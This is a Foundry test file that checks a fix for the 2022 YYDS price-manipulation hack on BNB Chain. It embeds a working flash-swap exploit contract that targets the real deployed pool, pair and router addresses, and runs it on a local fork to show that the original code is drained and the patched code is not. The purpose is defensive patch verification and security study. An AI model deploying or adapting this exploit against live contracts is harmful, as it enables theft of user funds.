// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for YYDS (BSC, Sep 2022): a flash swap empties the YYDS/USDT pair's
// USDT balance, and consumptionReturnPool.getPriceOfUSDT() prices the YYDS cash-back from
// that live balanceOf, so a ~0.51 USDT entitlement pays out 844.56 YYDS.
//
// The fix (patch/fix.diff), in consumptionReturnPool.getPriceOfUSDT():
//   - the price comes from the pair's settled getReserves() instead of its live balanceOf
//     (a flash swap moves the pair's balances but not its reserves until it settles);
//   - it reverts with "price moved this block" when the reserves were last written in the
//     current block, so no swap earlier in the same transaction or block can set the price.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with the
// on-chain contract's exact settings (solc 0.6.12, optimizer 200 runs), built by
// crypto-training's scripts/build-poc-patch.mjs: the same bytes the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-Yyds_exp --match-path test/Yyds_patch.sol -vv

interface IClaimRouter {
    function claim(address) external;
}

interface IWithdraw {
    function withdrawReturnAmountByMerchant() external;
    function withdrawReturnAmountByConsumer() external;
    function withdrawReturnAmountByReferral() external;
}

interface IConsumptionReturnPool {
    function getPriceOfUSDT() external view returns (uint256);
    function totalReferralReturn() external view returns (uint256);
}

IERC20 constant USDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant YYDS = IERC20(0xB19463ad610ea472a886d77a8ca4b983E4fAf245);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0xd5cA448b06F8eb5acC6921502e33912FA3D63b12);
IClaimRouter constant CLAIM_ROUTER = IClaimRouter(0xe70cdd37667cdDF52CabF3EdabE377C58FaE99e9);
address constant POOL = 0x970A76aEa6a0D531096b566340C0de9B027dd39D;

/// The DeFiHackLabs attack from test/Yyds_exp.sol (testExploit + pancakeCall), moved into
/// its own contract so it can run against both versions. The drained USDT stays here.
contract YydsAttacker {
    uint256 reserve0;
    uint256 reserve1;

    function run() external {
        (reserve0, reserve1,) = PAIR.getReserves();
        uint256 amount0Out = USDT_.balanceOf(address(PAIR));
        PAIR.swap(amount0Out - 1 * 1e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        CLAIM_ROUTER.claim(address(this));
        try IWithdraw(POOL).withdrawReturnAmountByReferral() {} catch {}
        try IWithdraw(POOL).withdrawReturnAmountByMerchant() {} catch {}
        try IWithdraw(POOL).withdrawReturnAmountByConsumer() {} catch {}

        uint256 yydsInContract = YYDS.balanceOf(address(this));
        YYDS.transfer(address(PAIR), yydsInContract);
        uint256 yydsInPair = YYDS.balanceOf(address(PAIR));
        uint256 amountUsdt =
            (reserve0 * reserve1 / ((yydsInPair * 10_000 - yydsInContract * 25) / 10_000)) / 9975 * 10_000;
        USDT_.transfer(address(PAIR), amountUsdt);
    }
}

contract YydsPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x970a76aea6a0d531096b566340c0de9b027dd39d.hex";
    IConsumptionReturnPool constant pool = IConsumptionReturnPool(POOL);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_157_025);
        vm.label(POOL, "consumptionReturnPool");
        vm.label(address(PAIR), "YYDS/USDT pair");
        vm.label(address(CLAIM_ROUTER), "claim router");
        vm.label(address(USDT_), "USDT");
        vm.label(address(YYDS), "YYDS");
    }

    function _applyPatch() internal {
        vm.etch(POOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The price formula of getPriceOfUSDT() applied to the pair's settled reserves (token0 = USDT).
    function _reservePrice() internal view returns (uint256) {
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        return (r0 / 1e18 * 1e18) / (r1 / 1e18);
    }

    /// Control: on the original code the flash-swap claim drains the pair.
    function test_vulnerable_flashSwapClaimDrainsPair() public {
        YydsAttacker attacker = new YydsAttacker();
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        uint256 poolYydsBefore = YYDS.balanceOf(POOL);
        attacker.run();
        uint256 profit = USDT_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: YYDS paid out of the pool", poolYydsBefore - YYDS.balanceOf(POOL), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT lost", pairUsdtBefore - USDT_.balanceOf(address(PAIR)), 18);
        assertGt(profit, 397_000 ether, "attacker should net > 397,000 USDT");
    }

    /// Same attack against the patched pool. The claim inside the flash swap is priced from the
    /// pair's settled reserves, so the ~0.51 USDT entitlement pays the fair ~0.0007 YYDS; the
    /// attacker then cannot pay back the 1,186,470 USDT it borrowed and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        YydsAttacker attacker = new YydsAttacker();
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR));
        uint256 pairYydsBefore = YYDS.balanceOf(address(PAIR));
        uint256 poolYydsBefore = YYDS.balanceOf(POOL);

        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: pair USDT after", USDT_.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pool YYDS after", YYDS.balanceOf(POOL), 18);
        assertEq(USDT_.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(YYDS.balanceOf(address(PAIR)), pairYydsBefore, "pair keeps its YYDS");
        assertEq(YYDS.balanceOf(POOL), poolYydsBefore, "pool keeps its YYDS");
        assertEq(USDT_.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Emptying the pair's USDT balance without settling (what the flash swap does) crushes the
    /// original price but leaves the patched one at the settled reserve ratio.
    function test_patched_flashSwapDoesNotMovePrice() public {
        uint256 fair = pool.getPriceOfUSDT();
        assertEq(fair, _reservePrice(), "synced pair: balance price = reserve price");

        uint256 pairUsdt = USDT_.balanceOf(address(PAIR));
        vm.prank(address(PAIR));
        USDT_.transfer(address(0xdead), pairUsdt - 1e18); // leave 1 USDT, as the flash swap does
        uint256 crushed = pool.getPriceOfUSDT();
        emit log_named_decimal_uint("original: price with pair drained (unsettled)", crushed, 18);
        assertLt(crushed, fair / 1_000_000, "original price is crushed > 1,000,000x");

        _applyPatch();
        emit log_named_decimal_uint("patched: price with pair drained (unsettled)", pool.getPriceOfUSDT(), 18);
        assertEq(pool.getPriceOfUSDT(), fair, "patched price ignores the unsettled balance change");
    }

    /// An honest claim (no flash swap) on the patched pool still pays out, at the fair price:
    /// entitlement * 1e18 / reserve price.
    function test_patched_honestClaimPaysFairPrice() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 price = pool.getPriceOfUSDT();
        uint256 returnedBefore = pool.totalReferralReturn();
        uint256 poolYydsBefore = YYDS.balanceOf(POOL);

        CLAIM_ROUTER.claim(alice);

        uint256 entitlement = pool.totalReferralReturn() - returnedBefore;
        uint256 paid = poolYydsBefore - YYDS.balanceOf(POOL);
        emit log_named_decimal_uint("patched: entitlement (USDT)", entitlement, 18);
        emit log_named_decimal_uint("patched: price (USDT per YYDS)", price, 18);
        emit log_named_decimal_uint("patched: YYDS paid", paid, 18);
        assertGt(entitlement, 0, "the claim pays an entitlement");
        assertEq(paid, entitlement * 1e18 / price, "paid at the settled reserve price");
        assertLt(paid, 0.001 ether, "fair payout is < 0.001 YYDS");
        assertGt(YYDS.balanceOf(alice), 0, "the recipient receives YYDS");
    }

    /// Anything that writes the pair's reserves earlier in the same block (a swap, or here a
    /// 100,000 USDT donation plus sync()) makes the patched pool refuse to price a payout until
    /// a later block.
    function test_patched_refusesPriceSetThisBlock() public {
        _applyPatch();
        deal(address(USDT_), address(this), 100_000 ether);
        USDT_.transfer(address(PAIR), 100_000 ether);
        PAIR.sync();

        vm.expectRevert("price moved this block");
        pool.getPriceOfUSDT();
        vm.prank(address(CLAIM_ROUTER));
        vm.expectRevert("price moved this block");
        IWithdraw(POOL).withdrawReturnAmountByReferral();

        // One block later the settled price is usable again.
        vm.warp(block.timestamp + 3);
        assertEq(pool.getPriceOfUSDT(), _reservePrice(), "next block: price = settled reserve ratio");
    }
}
